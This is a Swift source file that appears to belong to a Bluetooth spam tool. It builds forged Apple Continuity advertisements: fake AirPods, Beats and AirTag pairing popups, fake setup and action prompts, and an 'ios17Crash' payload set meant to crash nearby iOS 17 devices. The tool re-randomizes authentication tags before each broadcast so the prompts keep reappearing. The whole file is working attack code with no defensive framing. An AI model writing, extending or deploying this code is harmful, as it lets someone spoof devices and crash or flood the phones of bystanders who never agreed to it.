import Foundation

public enum ContinuityGenerator {
    public static let nearbyActions: [String: String] = [
        "13": "AppleTV AutoFill",
        "27": "AppleTV Connecting...",
        "20": "Join This AppleTV?",
        "19": "AppleTV Audio Sync",
        "1E": "AppleTV Color Balance",
        "09": "Setup New iPhone",
        "02": "Transfer Phone Number",
        "0B": "HomePod Setup",
        "01": "Setup New AppleTV",
        "06": "Pair AppleTV",
        "0D": "HomeKit AppleTV Setup",
        "2B": "AppleID for AppleTV?",
        "05": "Apple Watch",
        "24": "Apple Vision Pro",
        "2F": "Connect to other Device",
        "21": "Software Update"
    ]

    public static let ios17CrashActions: [String: String] = [
        "13": "AppleTV AutoFill",
        "27": "AppleTV Connecting...",
        "20": "Join This AppleTV?",
        "19": "AppleTV Audio Sync",
        "1E": "AppleTV Color Balance",
        "09": "Setup New iPhone",
        "02": "Transfer Phone Number",
        "0B": "HomePod Setup",
        "01": "Setup New AppleTV",
        "06": "Pair AppleTV",
        "0D": "HomeKit AppleTV Setup",
        "2B": "AppleID for AppleTV?"
    ]

    public static let deviceModels: [String: String] = [
        "0E20": "AirPods Pro",
        "0A20": "AirPods Max",
        "0220": "AirPods",
        "0F20": "AirPods 2nd Gen",
        "1320": "AirPods 3rd Gen",
        "1420": "AirPods Pro 2nd Gen",
        "1020": "Beats Flex",
        "0620": "Beats Solo 3",
        "0320": "Powerbeats 3",
        "0B20": "Powerbeats Pro",
        "0C20": "Beats Solo Pro",
        "1120": "Beats Studio Buds",
        "0520": "Beats X",
        "0920": "Beats Studio 3",
        "1720": "Beats Studio Pro",
        "1220": "Beats Fit Pro",
        "1620": "Beats Studio Buds+"
    ]

    public static let airtagModels: [String: String] = [
        "0055": "AirTag",
        "0030": "Hermes AirTag"
    ]

    public static let deviceColors: [String: [(code: String, name: String)]] = [
        "0E20": [("00", "White")],
        "0A20": [("00", "White"), ("02", "Red"), ("03", "Blue"), ("0F", "Black"), ("11", "Light Green")],
        "0220": [("00", "White")],
        "0F20": [("00", "White")],
        "1320": [("00", "White")],
        "1420": [("00", "White")],
        "1020": [("00", "White"), ("01", "Black")],
        "0620": [("00", "White"), ("01", "Black"), ("06", "Gray"), ("07", "Gold/White"), ("08", "Rose Gold"), ("0E", "Violet/White"), ("0F", "Bright Red"), ("12", "Dark Red"), ("13", "Swamp Green"), ("14", "Dark Gray"), ("15", "Dark Blue"), ("5B", "Gold"), ("5C", "Silver")],
        "0320": [("00", "White"), ("01", "Black"), ("0B", "Gray/Blue"), ("0C", "Gray/Red"), ("0D", "Gray/Green"), ("12", "Red"), ("15", "Deep Blue")],
        "0B20": [("00", "White"), ("02", "Yellowish Green"), ("03", "Blue"), ("04", "Black"), ("05", "Pink"), ("06", "Red"), ("0D", "Sky Blue")],
        "0C20": [("00", "White"), ("01", "Black")],
        "1120": [("00", "White"), ("01", "Black"), ("02", "Red"), ("03", "Blue"), ("04", "Pink"), ("06", "Silver")],
        "0520": [("00", "White"), ("01", "Black"), ("02", "Blue"), ("05", "Gray"), ("1D", "Pink"), ("25", "Dark/Red")],
        "0920": [("00", "White"), ("01", "Black"), ("02", "Red"), ("03", "Blue"), ("18", "Shadow Gray"), ("19", "Desert Sand"), ("26", "Midnight Black")],
        "1720": [("00", "White"), ("01", "Black")],
        "1220": [("00", "White"), ("01", "Black"), ("02", "Pink"), ("03", "Grey/White"), ("05", "Neon Green"), ("06", "Night Blue")],
        "1620": [("00", "Black"), ("01", "White"), ("02", "Transparent"), ("03", "Silver"), ("04", "Pink")]
    ]

    public static func actionModals() -> [AdvertisementSet] {
        nearbyActions.sorted(by: { $0.value < $1.value }).map { (actionHex, title) in
            let header = Data(hexString: "0F05C0\(actionHex)") ?? Data()
            let authTag = ContinuityRandomizer.randomBytes(count: 3)
            let mfg = ManufacturerSpecificData(manufacturerID: BleManufacturerID.apple.rawValue, payload: header + authTag)
            return AdvertisementSet(
                title: title,
                target: .iOS,
                type: .continuityActionModals,
                range: .unknown,
                payload: BleAdvertisePayload(manufacturerData: [mfg])
            )
        }
    }

    public static func ios17Crash() -> [AdvertisementSet] {
        ios17CrashActions.sorted(by: { $0.value < $1.value }).map { (actionHex, title) in
            let header = Data(hexString: "0F05C0\(actionHex)") ?? Data()
            let authTag = ContinuityRandomizer.randomBytes(count: 3)
            let appendix = Data(hexString: "000010") ?? Data()
            let randAppendix = ContinuityRandomizer.randomBytes(count: 3)
            let mfg = ManufacturerSpecificData(
                manufacturerID: BleManufacturerID.apple.rawValue,
                payload: header + authTag + appendix + randAppendix
            )
            return AdvertisementSet(
                title: title,
                target: .iOS,
                type: .continuityIos17Crash,
                range: .far,
                payload: BleAdvertisePayload(manufacturerData: [mfg])
            )
        }
    }

    public static func newDevices() -> [AdvertisementSet] {
        deviceModels.sorted(by: { $0.value < $1.value }).map { (modelHex, name) in
            let payload = makeProximityPayload(prefixHex: "07", modelHex: modelHex, colorHex: "00")
            let mfg = ManufacturerSpecificData(manufacturerID: BleManufacturerID.apple.rawValue, payload: payload)
            return AdvertisementSet(
                title: "New \(name)",
                target: .iOS,
                type: .continuityNewDevice,
                range: .close,
                payload: BleAdvertisePayload(manufacturerData: [mfg])
            )
        }
    }

    public static func notYourDevices() -> [AdvertisementSet] {
        var results: [AdvertisementSet] = []
        for (modelHex, name) in deviceModels.sorted(by: { $0.value < $1.value }) {
            let colors = deviceColors[modelHex] ?? [("00", "White")]
            for (colorCode, colorName) in colors {
                let payload = makeProximityPayload(prefixHex: "01", modelHex: modelHex, colorHex: colorCode)
                let mfg = ManufacturerSpecificData(manufacturerID: BleManufacturerID.apple.rawValue, payload: payload)
                results.append(
                    AdvertisementSet(
                        title: "Not your \(name) (\(colorName))",
                        target: .iOS,
                        type: .continuityNotYourDevice,
                        range: .close,
                        payload: BleAdvertisePayload(manufacturerData: [mfg])
                    )
                )
            }
        }
        return results
    }

    public static func newAirtags() -> [AdvertisementSet] {
        airtagModels.sorted(by: { $0.value < $1.value }).map { (modelHex, name) in
            let payload = makeProximityPayload(prefixHex: "05", modelHex: modelHex, colorHex: "00")
            let mfg = ManufacturerSpecificData(manufacturerID: BleManufacturerID.apple.rawValue, payload: payload)
            return AdvertisementSet(
                title: "New \(name)",
                target: .iOS,
                type: .continuityNewAirtag,
                range: .close,
                payload: BleAdvertisePayload(manufacturerData: [mfg])
            )
        }
    }

    /// Re-randomizes auth tags, battery levels, and lid counters prior to each transmission cycle.
    public static func prepareForTransmit(_ set: AdvertisementSet) -> AdvertisementSet {
        var copy = set
        guard var mfg = copy.payload.manufacturerData.first,
              mfg.manufacturerID == BleManufacturerID.apple.rawValue else {
            return copy
        }
        var bytes = [UInt8](mfg.payload)
        switch copy.type {
        case .continuityActionModals, .continuityIos17Crash:
            if bytes.count >= 7 {
                let action = bytes[3]
                if action == 0x20 && Bool.random() { bytes[2] = 0xBF }
                if action == 0x09 && Bool.random() { bytes[2] = 0x40 }
                if copy.type == .continuityActionModals && action == 0x21 { bytes[2] = 0x40 }
                bytes[4] = UInt8.random(in: 0...255)
                bytes[5] = UInt8.random(in: 0...255)
                bytes[6] = UInt8.random(in: 0...255)
                if copy.type == .continuityIos17Crash && bytes.count >= 13 {
                    bytes[10] = UInt8.random(in: 0...255)
                    bytes[11] = UInt8.random(in: 0...255)
                    bytes[12] = UInt8.random(in: 0...255)
                }
            }
        case .continuityNewDevice, .continuityNotYourDevice, .continuityNewAirtag:
            if bytes.count >= 27 {
                bytes[6] = ContinuityRandomizer.randomBudsBatteryByte()
                bytes[7] = ContinuityRandomizer.randomChargingCaseBatteryByte()
                bytes[8] = ContinuityRandomizer.randomLidOpenCounter()
                for i in 11...26 {
                    bytes[i] = UInt8.random(in: 0...255)
                }
            }
        default:
            break
        }
        mfg.payload = Data(bytes)
        copy.payload.manufacturerData[0] = mfg
        return copy
    }

    private static func makeProximityPayload(prefixHex: String, modelHex: String, colorHex: String) -> Data {
        var data = Data(hexString: "0719\(prefixHex)\(modelHex)55") ?? Data()
        data.append(ContinuityRandomizer.randomBudsBatteryByte())
        data.append(ContinuityRandomizer.randomChargingCaseBatteryByte())
        data.append(ContinuityRandomizer.randomLidOpenCounter())
        data.append(Data(hexString: "\(colorHex)00") ?? Data([0x00, 0x00]))
        data.append(ContinuityRandomizer.randomBytes(count: 16))
        return data
    }
}
